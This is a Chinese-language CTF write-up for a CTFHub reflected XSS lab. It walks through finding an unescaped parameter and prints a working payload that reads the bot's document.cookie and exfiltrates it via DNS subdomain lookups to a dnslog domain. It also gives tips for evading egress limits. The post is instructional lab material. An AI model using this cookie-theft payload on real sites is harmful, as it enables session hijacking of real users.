---
layout: post
title: CTFHub反射型XSS Writeup
date: "2026-12-01 18:30:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS反射型
- 地址：http://challenge-34091f721d6268dc.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：反射型XSS、bot访问、DNS外带

## 三、解题思路

页面只有一个name参数，回显在h1里。提交script标签后原样出现在HTML中，说明没有转义。

flag不在页面里，而在bot的cookie里。页面下方有Send URL to Bot，提交地址后bot会带着自己的cookie访问。

思路分两步：先让页面执行脚本，再把document.cookie通过DNS带出来。

## 四、解题步骤

1、确认反射点。访问：

```
http://靶机/?name=<script>alert(1)</script>
```

返回的HTML里出现未转义的script标签。

2、准备外带。用dnslog.cn取一个域名，脚本把cookie拼到子域名上请求，浏览器会发起DNS查询，dnslog记录里就能看到。

3、构造payload，注意只用双引号：

```
<script>new Image().src="http://"+document.cookie.replace(/[^a-zA-Z0-9]/g,"")+".你的dnslog域名/"</script>
```

replace那一步是把cookie里的花括号、分号去掉，否则不合法的主机名发不出DNS请求。

4、提交给bot。把带payload的完整URL用表单提交到/submit，返回code为0。

5、读记录。刷新dnslog，看到子域名，去掉非字母数字后还原成ctfhub{...}。

6、提交flag，平台返回正确。

## 五、踩坑记录

**坑一：以为反射就能直接出flag**

现象：页面执行alert，但没有flag。

原因：flag在bot的cookie里，你自己的浏览器没有。

解决：必须让bot访问，再把cookie带出来。

**坑二：外带服务不通**

现象：webhook.site第一次能建token，后面请求直接连不上。

原因：外部服务不稳定，网络也有波动。

解决：换DNS外带，dnslog在国内可用，只依赖DNS解析，比HTTP回调稳。

**坑三：cookie里的特殊字符**

现象：直接把document.cookie拼进域名，DNS没有记录。

原因：cookie含花括号和分号，主机名非法，请求根本没发出去。

解决：先用replace把非字母数字去掉，只保留能作为主机名的字符。

## 六、问题与解答

**问：反射型和存储型有什么区别。**

答：反射型payload在URL参数里，受害者点链接才触发；存储型payload存在服务端，任何人访问页面都会触发。

**问：为什么用new Image而不是fetch。**

答：Image请求不受跨域限制，也不需要处理响应，发出去就完事，最适合外带。

**问：为什么要提交给bot。**

答：flag只存在于bot的会话里，只有它访问你的payload，脚本才能在它的上下文里读到cookie。

**问：DNS外带的原理。**

答：脚本把数据拼成子域名发起请求，DNS服务器会记录这次查询，查询日志就是数据通道，不需要对方能访问你的服务器。

## 七、总结

1、XSS的第一步是确认反射点是否转义，第二步才考虑怎么把数据带出来。
2、bot是这类题的关键角色，flag通常在它的cookie里。
3、外带优先选DNS，稳定且不受出口限制。
4、拼接前必须过滤特殊字符，否则请求发不出去。
